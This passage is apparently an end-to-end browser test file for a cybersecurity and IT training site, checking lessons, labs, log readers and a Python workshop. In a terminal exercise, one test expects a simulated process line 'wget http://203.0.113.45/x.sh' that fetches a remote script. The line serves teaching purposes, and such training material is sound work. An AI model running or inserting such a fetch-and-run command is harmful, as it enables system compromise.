// The outage clock and the IPv6 reader (14 Dec): Explore views that teach RPO/RTO and IPv6 by trying them.
await journey("plan for the worst day and read an IPv6 address", async () => {
  for (const width of [1280, 390]) {
    const theme = width > 600 ? "dark" : "light";
    let page = await open("#lesson-network-ops", width, theme);
    await page.waitForSelector('.ox [data-ox="site"][data-k="hot"]');
    if (!/Too many orders lost and Down for too long/.test(await page.locator(".xc-verdict").innerText())) problems.push(`outage @${width}: nightly and cold didn't miss both targets`);
    await page.click('[data-ox="site"][data-k="hot"]');
    if (!/only with the data it was given/.test(await page.locator(".xc-verdict").innerText())) problems.push(`outage @${width}: a hot site on old data wasn't explained`);
    await page.click('[data-ox="backup"][data-k="repl"]');
    if (!/overpaying/.test(await page.locator(".xc-verdict").innerText())) problems.push(`outage @${width}: replication and a hot site wasn't flagged as dearer than needed`);
    await page.click('[data-ox="site"][data-k="warm"]');
    if (!/lowest cost/.test(await page.locator(".xc-verdict").innerText())) problems.push(`outage @${width}: replication and a warm site wasn't the good plan`);
    if ((await page.locator(".ox-fill.good").count()) !== 2) problems.push(`outage @${width}: both bars should be within target`);
    await overflow(page, `outage @${width}`); await page.close();
    page = await open("#lesson-network-modern", width, theme);
    await page.waitForSelector(".v6 #v6-addr");
    await page.fill("#v6-addr", "2001:0db8:0000:0000:0000:ff00:0042:8329");
    if (!(await page.locator(".v6-steps").innerText()).includes("2001:db8::ff00:42:8329")) problems.push(`ipv6 @${width}: typing a full address didn't shorten it`);
    await page.click('.v6 [data-v6x="2"]');
    if (!/00-1a-2b-3c-4d-5e/.test(await page.locator(".v6-out").innerText())) problems.push(`ipv6 @${width}: the EUI-64 example didn't give its MAC`);
    await page.click('.v6 [data-v6x="7"]');
    if (!/only once/.test(await page.locator(".v6-out").innerText())) problems.push(`ipv6 @${width}: the broken address wasn't explained`);
    await page.click('.v6 [data-v6v="sdn"]'); await page.click('.v6 [data-v6s="sdn"]');
    if (!/Places to change a rule: 1/.test(await page.locator(".v6-sdnpic").innerText())) problems.push(`ipv6 @${width}: the SDN view didn't show one place to change`);
    await page.click('.see-switch [data-view="explainer"]');
    if (!(await page.locator("#l-xpl").isVisible()) || (await page.locator("#l-explore").isVisible())) problems.push(`ipv6 @${width}: the Walk-through switch didn't swap to the zero trust explainer`);
    await overflow(page, `ipv6 @${width}`); await page.close();
  }
});

// Signature features: the thing that makes each of these pages worth visiting must still be there. A rewrite once
// dropped the VLAN lab's live colour-coded diagram and addressing table (10 Nov) and nothing noticed until the owner
// did (19 Nov); if one of these goes missing, the build fails instead.
const SIGNATURE = {
  "#lab-parts-that-fit": [".pt-svg .pt-socket", ".pt-svg .pt-stick", "[data-pt=\"drive:nvme\"]", "#bn-go"],
  "#lab-pull-a-drive": [".rd-svg .rd-b.par", "[data-rd=\"level:6\"]", "[data-rd=\"ticket\"]"],
  "#lab-run-the-cable": [".cr-pic .cr-coat", "[data-cr=\"cable:os2\"]", "#bn-go"],
  "#lab-share-and-folder": [".sr-pic .sr-folder", "[data-sr=\"temps:deny\"]", "#bn-go"],
  "#lab-clean-the-pc": [".cp-svg .cp-warn", "#cp-facts li", "[data-cp=\"safe\"]"],
  "#lab-lock-the-switch": [".sd-pic .hw-k-switch", ".sd-cfg pre", "[data-sd=\"snoop:trust\"]"],
  "#lab-which-way-out": ["[data-rtq]", ".rt-pic .hw-k-router", "#rt-tables pre", "#rt-go"],
  "#lab-decoy-file": [".dc-pic .dc-file", ".dc-pic .hw-k-server", "[data-dc=\"ignore:pair\"]", "#dc-go"],
  "#lab-choose-a-supplier": ["[data-req]"],
  "#lab-save-the-evidence": [".ev-svg .ev-win", "[data-ev=\"memory\"]", "#ev-items li"],
  "#lab-attack-path": ["#ap-n-fs", "[data-def=\"tasks\"]", "#ap-stages li"],
  "#lab-write-the-finding": [".fd-gauge", "#fd-steps [data-down]", "#fd-chat [data-reply]"],
  "#lab-peel-the-payload": ["#pl-onion circle", "[data-op=\"utf16\"]", "#pl-val"],
  "#lab-three-ways-to-root": ["#pe-suid", "#pe-cmd", "#pe-legend li"],
  "#lab-talk-to-the-api": ["#api-go", "#api-form select", ".api-fix"],
  "#lab-syn-flood": ["#sf-p2", "#sf-cells i", "[data-set=\"cookies\"]"],
  "#lab-man-in-the-middle": ["#mm-sw-att", "#mm-tables table", "[data-act=\"dai\"]"],
  "#lab-bits-on-the-wire": ["#bw-path", ".bw-switches .bw-sw", "#bw-read .bw-nib"],
  "#agency": [".ag-badge > img", ".ag-b-name", ".ag-b-stamps .ag-bstamp"],
  "#service-desk": [".sd-ladder .sd-rung", ".sd-queue li", ".sd-says li", 'nav.tabs a[href="#work"][aria-current="page"]'],
  "#progress": [".mv-qr svg", "#mv-link", "[data-mv=\"copy\"]"],
  "#work": [".wk-card .wk-media img", '.wk-card a[href^="#lab-service-desk-"]', '.wk-card a[href^="#agency-"]', 'nav.tabs a[href="#work"][aria-current="page"]'],
  "#cves": ['.seg-switch a[href="#news"]', 'nav.tabs a[href="#news"][aria-current="page"]'],
  "#lab-vlans": ["#v-diagram svg", "#v-diagram [data-seg]", ".vl-table table", "#v-now", "#v-tasks li", "#v-panel .sw-panel", "#v-now [data-nowhint]", "#tellme .tellme-form"],
  "#lab-intervlan": ["#v-diagram svg", ".vl-table table", "#v-now", "#v-now [data-nowhint]"],
  "#lab-linux-terminal": ["#t-pr .pm-seg", "#t-cmd .ln-p", "#t-now", "#t-now [data-nowhint]", "#t-tasks li", "#t-in"],
  "#lab-tool-head": ["#t-now", "#t-tasks li", "#t-in"],
  "#lab-net-detective": ["#t-now", "#t-now [data-nowhint]", "#t-tasks li", "#nd-links .nd-link"],
  "#lab-recon-basics": ["#t-now", ".scope-note", "#t-tasks li"],
  "#lab-sqli-log": [".ln-anat [data-anat-part]", "#lab-pre .lr-row", ".ln-anat .lr-guide", ".simplification", ".safe-note[data-safe=\"attacklog\"]"],
  "#lab-permissions": ["#pm-anat .pm-big", "#pm-now [data-nowhint]", "#pm-matrix table", ".pm-bits", "#pm-tasks li"],
  "#lab-network-builder": ["main svg", ".nb-toolbar [aria-keyshortcuts]", "#nb-redo", ".nb-zoom #nb-fit", ".nb-status #nb-help", "#nb-st-prob", "#nb-trace", '[data-mode="fix"]', "#nb-st-ports", "#nb-pp"],
  "#lab-finding-the-server": [".jr-foundations", ".jr-foundation-note", '.jr-foundation-links a[href="#path-network-engineer"]', '.jr-foundation-links a[href="#lesson-networking"]', '.jr-foundation-links a[href="#build-network-builder"]'],
  "#lab-one-request": [".jr-foundations", ".jr-foundation-note", '.jr-foundation-links a[href="#lab-finding-the-server"]'],
  "#lab-firewall-packet": ["#fwg-chip", ".fwg-rule"],
  "#lab-telnet-ssh": ["#tap-svg", "#tap-go"],
  "#lab-sqli-shop": [".bw #ws-u", "#sq-behind", "#sq-safe"],
  "#lab-malware-tree": [".pt-node", "#lab-pre", "#lab-tree [data-pt-at]", "#lab-read .lr-line"],
  "#log-search": ["#lg-lines .lr-row", "#lg-read .lr-line", "#lg-read .lr-glance", ".lr-guide"],
  "#lesson-networking": [".flow .flow-stage", ".flow-node", "#l-start .keys li", "#l-start .l-matters"],
  "#lesson-zero-day": [".zd-svg", "#zd-n"],
  "#lesson-attack-models": [".kc-chain", "[data-run]"],
  "#lesson-wireless": [".wf-svg .wf-ap", ".wf-band", ".wf-goals"],
  "#lesson-ai-security": [".ai-mails .ai-mail", ".ai-glist [data-g]", "[data-run]", ".see-switch [data-view=\"explainer\"]", ".see-switch [data-view=\"diagram\"]"],
  "#lesson-frameworks": [".xc-frameworks .xc-o", ".xc-verdict", ".xc-frameworks .xg-t"],
  "#lesson-malware": [".xc-malware .mw-net .hw-k-server", ".xc-tally"],
  "#lesson-supply-chain": [".xc-supply .xc-o", ".xc-tally", ".xc-supply .np-pic .hw-k-firewall"],
  "#lesson-law": [".xc-law .xc-o", ".xc-rows", ".xc-law .xg-t"],
  "#lesson-osint": [".xc-osint .os-map .os-atk", ".xc-rows"],
  "#lesson-nation-state": [".xc-apt .xc-tally", ".xc-rows", ".xc-apt .np-pic .np-mark"],
  "#lesson-linux": ["#lx-in", "#lx-pr .pm-seg", ".lx-bit", ".lx-job"],
  "#lesson-network-ops": [".ox .ox-track", ".ox .ox-target", "[data-ox]"],
  "#lesson-network-modern": [".v6 #v6-addr", ".v6-halves", ".v6-steps", "[data-v6v=\"sdn\"]", "#l-xpl"],
  "#lab-service-desk-1": [".hd-app .hd-titlebar", ".hd-signin [data-start]", ".hd-statusbar [data-askrestart]", ".hd-ladder", ".hd-list .hd-qitem", ".hd-work"],
  "#lab-mobile-faults": [".bn-svg", ".bn-fact", ".bn-moves [data-move]"],
  "#lab-kit-the-office": [".kt-svg", ".kt-fact", ".kt-moves button"],
  "#lab-safe-hands": [".sh-svg", ".sh-fact", ".sh-moves button"],
  "#lab-ticket-manner": [".tm-svg", ".tm-fact", ".tm-moves button"],
  "#lesson-ransomware": ["main .xpl"],
  "#lesson-computer-anatomy": [".pc-shot img", ".pc-pin", ".pc-detail", ".pc-part-list"],
  "#missions": [".pr-feature .lcard", ".pr-feature .pr-feature-go", ".pr-journeys a[href=\"#path-it-support\"]", ".pr-journeys a[href=\"#path-attack-defence\"]", ".pr-journeys a[href=\"#path-network-engineer\"]", ".pr-journeys a[href=\"#path-soc\"]", ".pr-journeys a[href=\"#path-ot-security\"]"],
  "#path-attack-defence": [".steps li", "text=Optional learning path", "#leads-h"],
  "#path-ot-security": [".steps li", "text=Optional learning path", "#leads-h"],
  "#cert-security-plus": [".cert-version [value='security-plus']", ".cert-version [value='security-plus-v8']"],
  "#exams": [".xdials .xdial svg"],
  "#learn": [".lmap .lmap-stop", ".lmap-head .btn", "#lessons-top", "#lgrid .lcard"],
  "#build": [".build-grid .build-card", ".build-card .btn.brand"],
  "#python": [".py-editor-panel", "#py-code", "#py-run", "#py-topic-list"],
  "#build-system-builder": [".sb-machine", "#sb-check-list", "#sb-test"],
  "#build-security-builder": [".secb-machine", "#secb-check-list", "#secb-test"],
  "#lab-win-ps-pipeline": ["#t-pr .pm-seg", "#t-now", "#t-tasks li", "#t-in"],
  "#lab-win-compare": ["#t-pr .pm-seg", "#t-now", "#t-tasks li", "#t-in"],
  "#today": [".home-hero .hh-screen", ".home-hero .hm-frame .hm-glass", ".home-build", '.home-build a[href="#build"]', '.home-build a[href="#build-network-builder"]'],
};
// "Read this line" (10 Dec): on the desk, a searched log line is taken apart and every field explained, so a newcomer
// never needs a search engine to know what op= or src= means. Arrow keys move through the lines.
await journey("read a log line on the Agency desk", async () => {
  const page = await open("#agency-shift-02", 1280, "dark", null);
  await page.click("#ag-tap");
  await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
  await page.click("#ag-desk-go");
  await page.waitForSelector("#ag-desk:not([hidden])");
  await page.click('[data-alert="a1"]');
  await page.click('[data-src="mail-audit"]').catch(() => {});
  await page.fill("#ag-q", "MailItemsAccessed");
  await page.click("#ag-form button[type=submit]");
  await page.waitForFunction(() => /MailItemsAccessed/.test(document.querySelector("#ag-read")?.textContent || ""));
  const read = await page.locator("#ag-read").innerText();
  if (!/opened or read emails/i.test(read)) problems.push("agency reader: MailItemsAccessed wasn't explained");
  if (!/From where/i.test(read) || !/203\.0\.113\.58/.test(read)) problems.push("agency reader: src wasn't read as where it came from");
  await page.locator(".lr-row").first().focus();
  await page.keyboard.press("ArrowDown");
  if ((await page.locator('.lr-row[aria-pressed="true"]').count()) !== 1 || !(await page.evaluate(() => document.activeElement?.matches('.lr-row[aria-pressed="true"]')))) problems.push("agency reader: the arrow keys didn't move to and read the next line");
  if (!/src/.test(await page.locator(".lr-guide").textContent())) problems.push("agency reader: the field guide doesn't list src");
  await page.close();
});

// Simulator labs save part-way (11 Dec): type, leave, come back, carry on; the shell is where you left it.
await journey("leave a terminal lab and carry on", async () => {
  const cases = [
    ["#lab-linux-terminal", 390, async p => { await p.fill("#t-in", "cd /var/log"); await p.press("#t-in", "Enter"); }, async p => /\/var\/log/.test(await p.textContent("#t-ps"))],
    ["#lab-vlans", 1280, async p => { await p.click('[data-dev="S2"]'); for (const c of ["enable", "configure terminal", "vlan 10"]) { await p.fill("#v-in", c); await p.press("#v-in", "Enter"); } }, async p => /S2\(config-vlan\)#/.test(await p.textContent("#v-ps"))],
    ["#lab-permissions", 1280, async p => { await p.fill("#pm-in", "chmod 600 /srv/payroll/salaries.csv"); await p.press("#pm-in", "Enter"); await p.locator("#pm-anat .pm-seg").first().waitFor(); }, async p => /chmod 600/.test(await p.textContent("#pm-out"))],
  ];
  for (const [route, width, act, back] of cases) {
    const page = await open(route, width, "dark");
    const id = route.slice(5);
    await page.evaluate(k => { try { localStorage.removeItem(k); } catch {} }, "pn-labrun:" + id);
    await page.reload(); await page.waitForSelector(".term-grid");
    await act(page);
    await page.reload(); await page.waitForSelector(".term-grid");
    if (!(await page.locator("#lab-resume").count())) { problems.push(`${route} @${width}: no "Carry on" after leaving part-way`); await page.close(); continue; }
    await page.click('[data-labresume="go"]');
    if (!(await back(page))) problems.push(`${route} @${width}: carrying on didn't put the lab back where it was`);
    if (await page.locator("#lab-resume").count()) problems.push(`${route} @${width}: the Carry on bar stayed after carrying on`);
    await overflow(page, `${route} carried on @${width}`);
    await page.evaluate(k => { try { localStorage.removeItem(k); } catch {} }, "pn-labrun:" + id);
    await page.close();
  }
});

// The client's admin centre (10 Dec, shift-05): open a user, make the change with a reason, see it done and logged.
await journey("disable a leaver's account in the client's admin centre", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#agency-shift-05", width, "dark", null);
    await page.evaluate(() => { try { localStorage.removeItem("pn-shift:shift-05"); } catch {} });
    await page.click("#ag-tap");
    await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
    await page.click("#ag-desk-go");
    await page.waitForSelector("#ag-desk:not([hidden])");
    await page.click("#ag-pt-open");
    await page.waitForSelector("#ag-pt[open] [data-pt-page=\"u-kmarsh\"]");
    await page.click('#ag-pt [data-pt-page="u-kmarsh"]');
    await page.click('#ag-pt [data-pt-do]');
    await page.selectOption("#ag-pt form select", { index: 1 });
    await page.click('#ag-pt form button[type="submit"]');
    await page.waitForSelector("#ag-pt .ag-pt-busy");
    await page.keyboard.press("Escape");
    await page.click("#ag-wait");  // five minutes: the change takes about three
    await page.click("#ag-pt-open");
    await page.click('#ag-pt [data-pt-page="u-kmarsh"]');
    const text = await page.locator("#ag-pt").innerText();
    if (!/Disabled \(sessions ended\)/.test(text) || !/done at/.test(text)) problems.push(`admin centre @${width}: the account didn't show as disabled after waiting`);
    await page.click('#ag-pt [data-pt-sec="log"]');
    if (!/Reason:/.test(await page.locator("#ag-pt").innerText())) problems.push(`admin centre @${width}: the change log doesn't show the reason`);
    await overflow(page, `admin centre @${width}`);
    await page.evaluate(() => { try { localStorage.removeItem("pn-shift:shift-05"); } catch {} });
    await page.close();
  }
});

// The same reader on a mission's log viewer ("The 3am logins", challenge mode).
// Missions save part-way (10 Dec): leave a challenge after two tools, come back, carry on where you were.
await journey("leave a mission and carry on", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#mission-dhcp", width, "dark");
    await page.evaluate(() => { try { localStorage.removeItem("pn-mission:dhcp"); } catch {} });
    await page.click('[data-mode="challenge"]');
    for (const t of ["ipconfig", "service"]) await page.click(`[data-tool="${t}"]`);
    const before = await page.locator("#m-console").innerText();
    await page.reload(); await page.waitForSelector("[data-mode]");
    if (await page.locator("#m-resume").isHidden()) { problems.push(`mission @${width}: no "Carry on" after leaving part-way`); await page.close(); continue; }
    await page.click('[data-resume="go"]');
    await page.waitForFunction(b => document.querySelector("#m-console")?.textContent === b, before, { timeout: 5000 }).catch(() => problems.push(`mission @${width}: carrying on didn't bring back the last tool's output`));
    await page.click('[data-tool="start"]');
    if (JSON.parse(await page.evaluate(() => localStorage.getItem("pn-mission:dhcp")) || "{}").acts?.length !== 3) problems.push(`mission @${width}: the carried-on run isn't saving`);
    await page.evaluate(() => { try { localStorage.removeItem("pn-mission:dhcp"); } catch {} });
    await page.close();
  }
});

await journey("read a log line in a mission", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#mission-ssh-brute", width, "dark", null);
    await page.click('[data-mode="challenge"]');
    await page.waitForSelector("#m-logout .lr-row", { timeout: 20000 });
    await page.fill("#m-logq", "Accepted");
    await page.click("#m-logform button[type=submit]");
    await page.waitForFunction(() => /Accepted/.test(document.querySelector("#m-read")?.textContent || ""));
    const read = await page.locator("#m-read").innerText();
    if (!/From where/i.test(read) || !/When/i.test(read)) problems.push("mission reader @" + width + ": the glance tiles are missing");
    await page.locator("#m-logout .lr-row").first().focus();
    await page.keyboard.press("ArrowDown");
    if ((await page.locator('#m-logout .lr-row[aria-pressed="true"]').count()) !== 1) problems.push("mission reader @" + width + ": arrow keys didn't move the reading");
    await overflow(page, "mission reader @" + width);
    await page.close();
  }
});

await journey("signature features", async () => {
  for (const [route, sels] of Object.entries(SIGNATURE)) {
    const page = await open(route, 1280, "dark");
    for (const sel of sels) {
      const found = await page.waitForSelector(sel, { state: "attached", timeout: 6000 }).then(() => true, () => false);
      if (!found) problems.push(`${route}: its signature feature "${sel}" is missing`);
    }
    await page.close();
  }
});

// 5 Dec audit: tool paths kept their order everywhere, so the A+ Core 2 route stopped at stop 2. Now a tool stop waits
// only for someone walking its own path; from another route, an exam page or a link it opens with a "recommended first"
// note. Every Agency shift is open from the start, with shift 1 marked as the place to start.
await journey("tool path stops keep their order on the path, and open with a note from elsewhere", async () => {
  const onTrail = async (trail, route) => {
    const page = await open("#path-" + trail, 1280, "dark", null);
    await page.evaluate(t => sessionStorage.setItem("pn-trail", t), trail);
    await page.goto(base + route); await page.waitForTimeout(600);
    return page;
  };
  let page = await onTrail("linux", "#lab-tool-head");
  if (!(await page.locator("main").innerText()).includes("stays shut until the one before it is done")) problems.push("#lab-tool-head: on the Linux path, a later stop should wait for the one before it");
  await page.close();
  for (const route of ["#lab-win-ip", "#lab-win-ps-users", "#lab-tool-grep"]) {
    page = await onTrail("a-plus-core-2", route);
    const text = await page.locator("main").innerText();
    if (text.includes("stays shut")) problems.push(`${route}: shut on the A+ Core 2 route`);
    if (!(await page.locator(".soft-gate a").count())) problems.push(`${route}: no "recommended first" note from the A+ Core 2 route`);
    if (!(await page.locator(".term-shell").count())) problems.push(`${route}: the terminal didn't open from the A+ Core 2 route`);
    await page.close();
  }
  page = await open("#lab-tool-py-count", 390, "light", null);
  if ((await page.locator("main").innerText()).includes("stays shut")) problems.push("#lab-tool-py-count: shut when opened from Practise");
  await page.close();
  page = await open("#agency-shift-02", 1280, "dark", null);
  if ((await page.locator("main").innerText()).includes("opens once")) problems.push("#agency-shift-02: shut for a new learner (every shift is open)");
  await page.close();
  page = await open("#agency", 1280, "dark", null);
  if (!/Start here/.test(await page.locator(".ag-rota").innerText())) problems.push("#agency: the rota doesn't say where to start");
  await page.close();
});

await journey("each tab's own name is an address", async () => {
  for (const [route, h1] of [["#practise", "Practise by doing"], ["#practice", "Practise by doing"], ["#home", "LEARN IT"]]) {
    const page = await open(route, 390, "light", null);
    if (!(await page.locator("main h1").first().innerText()).toUpperCase().includes(h1.toUpperCase())) problems.push(`${route}: didn't open its tab`);
    await page.close();
  }
});

await journey("a newcomer gets one start on Practise and named starts on Learn", async () => {
  const page = await open("#missions", 390, "dark", null);
  const heads = await page.locator("main h2").allInnerTexts();
  if (heads.filter(t => /start here/i.test(t)).length !== 1) problems.push(`#missions: expected one "Start here", got ${JSON.stringify(heads)}`);
  const journeys = await page.locator(".pr-journeys a").evaluateAll(as => as.map(a => a.getAttribute("href")));
  if (journeys[0] !== "#path-it-support") problems.push(`#missions: journeys should open with IT Support, got ${journeys}`);
  if (await page.locator(".pr-start[open]").count()) problems.push("#missions: the other tracks' picks should start folded");
  await page.close();
  const learn = await open("#learn", 390, "dark", null);
  if (!/^new to it\?/i.test((await learn.locator(".lmap-head .btn").innerText()).trim())) problems.push("#learn: a fresh learner's map button should say who it is for");
  if (!/New to security\?/.test(await learn.locator(".learn-start").innerText())) problems.push("#learn: the basics link should say who it is for");
  await learn.close();
});

await journey("on a phone Patch never stands over something to press or read", async () => {
  for (const route of ["#missions", "#learn", "#lab-vlans", "#lesson-phishing", "#progress"]) {
    const page = await open(route, 390, "dark", null);
    await page.waitForTimeout(900);
    for (const at of ["top", "end"]) {
      if (at === "end") { await page.evaluate(() => scrollTo(0, document.documentElement.scrollHeight)); await page.waitForTimeout(700); }
      const under = await page.evaluate(() => {
        const el = document.querySelector(".pn-companion"); if (!el || el.matches(".pn-peek, .pn-tucked")) return [];
        const pr = el.querySelector(".pn-co-figure").getBoundingClientRect(), out = new Set();
        const meets = r => r.right > pr.left + 4 && r.left < pr.right - 4 && r.bottom > pr.top + 4 && r.top < pr.bottom - 4;
        for (const fx of [0.1, 0.3, 0.5, 0.7, 0.9]) for (const fy of [0.1, 0.3, 0.5, 0.7, 0.9]) {
          const hit = document.elementsFromPoint(pr.left + pr.width * fx, pr.top + pr.height * fy).find(n => !el.contains(n)); if (!hit) continue;
          const press = hit.closest("a, button, input, select, textarea, summary, label");
          const text = [...hit.childNodes].some(n => { if (n.nodeType !== 3 || !n.textContent.trim()) return false; const g = document.createRange(); g.selectNodeContents(n); return [...g.getClientRects()].some(meets); });
          if (press || text) out.add((press || hit).textContent.trim().slice(0, 40));
        }
        return [...out];
      });
      if (under.length) problems.push(`${route} @390 ${at}: Patch stands over ${JSON.stringify(under)}`);
    }
    await page.close();
  }
  // His unprompted greeting never lands on content either (8 Dec review: it covered a Practise card at 1280 px).
  for (const route of ["#missions", "#lab-sqli-log"]) {
    const desk = await open(route, 1280, "dark", null);
    await desk.waitForTimeout(2600);  // reduced motion: the greeting is due after 1.5 s
    const over = await desk.evaluate(() => {
      const el = document.querySelector(".pn-companion"), b = el?.querySelector(".pn-co-bubble"); if (!b || b.hidden) return [];
      const pr = b.getBoundingClientRect(), out = new Set();
      for (const fx of [0.1, 0.3, 0.5, 0.7, 0.9]) for (const fy of [0.1, 0.3, 0.5, 0.7, 0.9]) {
        const hit = document.elementsFromPoint(pr.left + pr.width * fx, pr.top + pr.height * fy).find(n => !el.contains(n));
        const u = hit?.closest("a, button, input, select, textarea, summary, label"); if (u) out.add(u.textContent.trim().slice(0, 40));
      }
      return [...out];
    });
    if (over.length) problems.push(`${route} @1280: Patch's greeting covers ${JSON.stringify(over)}`);
    await desk.close();
  }
  // Where he would cover a card he peeks from the edge, and the sliver still opens his menu.
  const page = await open("#missions", 390, "dark", null);
  await page.waitForTimeout(900);
  if (!(await page.locator(".pn-companion.pn-peek").count())) problems.push("#missions @390: Patch should peek beside the journey cards");
  else {
    const fig = await page.locator(".pn-co-figure").boundingBox();
    await page.mouse.click(fig.x + 8, fig.y + 30);
    if (!(await page.locator(".pn-companion.open .pn-co-acts button").count())) problems.push("#missions @390: tapping the peeking Patch should open his menu");
  }
  await page.close();
});

await journey("a new visitor can clock in to the first shift", async () => {
  const page = await open("#agency", 1280, "dark", null);
  if (!/Clock in/i.test(await page.locator(".ag-clockin").innerText())) problems.push("#agency: a new visitor can't clock in to shift 1");
  await page.close();
  const shift = await open("#agency-shift-01", 1280, "dark", null);
  if ((await shift.locator("main").innerText()).includes("opens once")) problems.push("#agency-shift-01: shut for a new visitor");
  await shift.close();
});

// New workshop regression journeys: persistence, path-aware back navigation and real Python execution.
await journey("System Builder restores saved controls and enforces read-only access", async () => {
  const page = await open("#build-system-builder", 1280, "dark");
  await page.locator('input[data-user="guest"]').uncheck();
  await page.locator('input[data-service="firewall"]').check();
  await page.locator('select[data-file="incident"][data-user="analyst"]').selectOption("read");
  await page.locator("#sb-test-user").selectOption("analyst");
  await page.locator("#sb-test-file").selectOption("incident");
  await page.locator("#sb-test-action").selectOption("write");
  await page.locator("#sb-test").click();
  if (!(await page.locator("#sb-access-result").innerText()).includes("cannot write")) problems.push("System Builder: read-only access allowed a write or gave no denial");
  await page.goto(base + "#build");
  await page.goto(base + "#build-system-builder");
  if (await page.locator('input[data-user="guest"]').isChecked()) problems.push("System Builder: Guest toggle did not restore saved disabled state");
  if (!(await page.locator('input[data-service="firewall"]').isChecked())) problems.push("System Builder: Firewall toggle did not restore saved enabled state");
  if (await page.locator('select[data-file="incident"][data-user="analyst"]').inputValue() !== "read") problems.push("System Builder: file permission did not restore saved read-only state");
  await page.close();
});
await journey("Security Builder restores saved controls and blocks RDP", async () => {
  const page = await open("#build-security-builder", 1280, "dark");
  await page.locator('input[data-control="firewall"]').check();
  await page.locator('select[data-rule="rdp"]').selectOption("block");
  await page.locator("#secb-test-service").selectOption("rdp");
  await page.locator("#secb-test").click();
  if (!(await page.locator("#secb-traffic-result").innerText()).includes("blocked")) problems.push("Security Builder: RDP was not blocked by the enabled firewall");
  await page.goto(base + "#build");
  await page.goto(base + "#build-security-builder");
  if (!(await page.locator('input[data-control="firewall"]').isChecked())) problems.push("Security Builder: firewall toggle did not restore saved state");
  if (await page.locator('select[data-rule="rdp"]').inputValue() !== "block") problems.push("Security Builder: RDP rule did not restore saved state");
  await page.close();
});
await journey("Linux terminal returns to its learning path", async () => {
  const page = await open("#path-linux", 1280, "dark");
  await page.locator('a[href="#lab-linux-terminal"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Linux")) problems.push("Linux terminal: back link does not name the Linux path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-linux");
  await page.close();
});
await journey("Linux terminal teaches commands before using them", async () => {
  const page = await open("#lab-tool-ps", 1280, "dark");
  const input = page.locator("#t-in"), output = page.locator("#t-out");
  await input.fill("help"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("Type help <command>"));
  await input.fill("help ps"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("A process is a program that is currently running"));
  const lesson = await output.innerText();
  if (!lesson.includes("PID") || !lesson.includes("controlling terminal") || !lesson.includes("ps aux | grep sshd")) problems.push("Linux terminal: help ps is missing option or output explanations");
  await input.fill("ps aux | grep wget"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("wget http://203.0.113.45/x.sh"));
  await input.fill("help pipe"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("output from the command on its left"));
  await page.close();
});
await journey("Windows terminal returns to its learning path", async () => {
  const page = await open("#path-windows", 1280, "dark");
  await page.locator('a[href="#lab-win-where"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Windows")) problems.push("Windows terminal: back link does not name the Windows path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-windows");
  await page.close();
});
await journey("Python tool path returns from its first terminal stop", async () => {
  const page = await open("#path-python", 1280, "dark");
  await page.locator('a[href="#lab-tool-py-run"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Python")) problems.push("Python terminal: back link does not name the Python path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-python");
  await page.close();
});
await journey("Python workshop runs learner code, input and debugging", async () => {
  const page = await open("#python", 1280, "dark");
  const setCode = async code => page.evaluate(value => {
    // CodeMirror 5 keeps its instance on the wrapper it puts after the textarea, not on the textarea it hides.
    const textarea = document.querySelector("#py-code"), cm = textarea?.nextElementSibling?.CodeMirror;
    if (cm) cm.setValue(value);
    else { textarea.value = value; textarea.dispatchEvent(new Event("input", { bubbles: true })); }
  }, code);
  await page.waitForFunction(() => {
    const textarea = document.querySelector("#py-code");
    return textarea && (textarea.nextElementSibling?.CodeMirror || getComputedStyle(textarea).display !== "none");
  }, null, { timeout: 20000 });
  await setCode('print("Hello, world!")');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("Hello, world!"), null, { timeout: 60000 });
  page.on("dialog", dialog => dialog.accept("Ada"));
  await page.locator('[data-topic="input"]').click();
  await setCode('name = input("Name? ")\nprint("Hello", name)');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("Ada"), null, { timeout: 30000 });
  await page.locator('[data-topic="errors"]').click();
  await setCode('number = 10\ntext = "5"\nprint(number + text)');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("TypeError"), null, { timeout: 30000 });
  await setCode('number = 10\ntext = "5"\nprint(number + int(text))');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("15"), null, { timeout: 30000 });
  await page.locator("#py-check").click();
  if (!(await page.locator("#py-feedback").innerText()).includes("Step complete")) problems.push("Python debugging: corrected code did not complete the exercise");
  await page.close();
});

// Read this line (10 Dec, replacing 20 Nov's "Read a line"): every log line is a button that the reader takes apart,
// and each labelled part is a real button that finds its value in the log.
await journey("Read this line in an evidence lab, and find a part in the log", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#lab-sqli-log", width, "dark");
    const rows = page.locator("#lab-pre .lr-row");
    await rows.first().waitFor();
    if (await rows.count() < 10) problems.push("Read this line @" + width + ": expected the log's lines as buttons");
    await rows.nth(2).click();
    const picked = (await rows.nth(2).textContent()).trim();
    if (await rows.nth(2).getAttribute("aria-pressed") !== "true") problems.push("Read this line @" + width + ": picked line not pressed");
    if (!(await page.locator("#lab-read .lr-line").textContent()).includes(picked.split(" ")[0])) problems.push("Read this line @" + width + ": reader didn't read the picked line");
    await rows.nth(2).focus(); await page.keyboard.press("ArrowDown");
